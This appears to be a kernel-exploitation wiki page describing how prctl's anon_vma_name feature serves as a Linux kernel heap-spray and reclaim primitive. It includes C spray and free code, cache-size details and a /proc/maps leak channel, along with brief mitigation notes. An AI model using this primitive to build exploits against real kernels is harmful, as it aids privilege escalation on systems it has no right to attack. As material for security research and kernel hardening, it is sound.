# anon_vma_name spray

> Use `prctl(PR_SET_VMA, PR_SET_VMA_ANON_NAME, ...)` to allocate attacker-controlled `struct anon_vma_name` objects in small kmalloc caches as a heap-spray / reclaim primitive.

## Mechanism

!!! note
    `prctl(PR_SET_VMA, PR_SET_VMA_ANON_NAME, addr, size, name)` makes the kernel allocate a
    `struct anon_vma_name` to hold a userspace-supplied VMA name. The name length is
    attacker-controlled and the object is allocated with `GFP_KERNEL` from the normal
    kmalloc caches, giving a flexible, no-cross-cache spray/reclaim primitive that can fill
    a freed slot of a chosen size. The reuse invariant: the kernel deduplicates by name, so
    each spray entry must use a **distinct** name, otherwise the existing `anon_vma_name`
    object is reused instead of a new one being allocated.

The object and its allocation site:

```c
struct anon_vma_name {
    struct kref kref;   /* 4-byte refcount header */
    char name[];        /* flexible array, attacker-sized */
};

anon_name = kmalloc(struct_size(anon_name, name, count), GFP_KERNEL);
```

With a 4-byte header and a name of >4 up to 80 bytes, allocations span roughly
**kmalloc-8 through kmalloc-96**.

## Walkthrough

Allocate and free sprayed objects:

```c
int rename_vma(unsigned long addr, unsigned long size, char *name) {
    return prctl(PR_SET_VMA, PR_SET_VMA_ANON_NAME, addr, size, name);
}

/* spray: each call MUST use a unique name string */
for (int i = 0; i < N; i++) {
    snprintf(buf, sizeof(buf), "spray-%d-%s", i, payload);
    rename_vma(map_addr, 0x1000, buf);
}

/* free a sprayed object (refcount -> 0) */
prctl(PR_SET_VMA, PR_SET_VMA_ANON_NAME, map_addr, 0x1000, NULL);
```

The name is rendered into `/proc/<pid>/maps` by `show_map_vma()` as
`"[anon_shmem:%s]"`, so reading maps discloses the bytes occupying the name field — a leak
channel, though printing stops at the first NUL byte:

```console
$ grep anon_shmem /proc/self/maps
7f...-7f... rw-p 00000000 00:00 0   [anon_shmem:spray-0-...]
```

!!! warning
    Requires `CONFIG_ANON_VMA_NAME` (enabled on common distros; verified on Linux 6.1.37).
    The NUL-truncation in `/proc/<pid>/maps` limits use as a read channel — it is most
    valuable as a controlled-size **fill/reclaim** object.

## Mitigation

The name leak is truncated at the first NUL byte, capping the readable window. Hardening
that isolates userspace-controlled-size allocations into dedicated buckets (kmem_buckets
style separation) reduces the spray's reliability against same-cache target objects.

## References

- [prctl anon_vma_name: An Amusing Linux Kernel Heap Spray](https://kaligulaarmblessed.github.io/post/prctlheapspray/)
